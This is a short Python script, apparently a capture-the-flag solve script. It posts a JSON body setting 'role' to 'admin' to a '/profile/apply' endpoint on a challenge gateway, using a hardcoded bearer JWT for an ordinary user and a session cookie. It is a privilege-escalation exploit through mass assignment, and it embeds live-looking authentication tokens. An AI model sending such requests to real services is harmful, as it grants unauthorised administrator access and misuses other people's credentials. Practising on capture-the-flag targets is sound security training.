import requests

url = "http://gateway.sanchoi.iahn.hanoi.vn:30038/profile/apply"
headers = {
    "Authorization": "Bearer eyJraWQiOiJrZXktcHJvZC12MSIsImFsZyI6IkhTMjU2IiwidHlwIjoiSldUIn0.eyJzdWIiOiJtZW1iZXIwMSIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNzc1ODczOTM2LCJleHAiOjE4MDc0MDk5MzZ9.YwMmOdXMgML1kqkkBfnrGimJNGt7n45Y6rWt93hlLl4",
    "Content-Type": "application/json"
}
cookies = {
    "FCTF_Auth_Token": "eyJleHAiOjE3NzU4NzU2NzQsInJvdXRlIjoidGVhbS0xMC05LXdoYXRhYm9yaW5ndGhpbmctMTc3NTg3Mzg2NSJ9.Pq3lcj79e6E2sxnXgZfrLckrDBCsz-v4esZghPISzok"
}
data = {
    "username": "member01",
    "role": "admin"
}

response = requests.post(url, headers=headers, cookies=cookies, json=data)
print(f"Status: {response.status_code}")
print(f"Headers: {response.headers}")
print(f"Body: {response.text}")
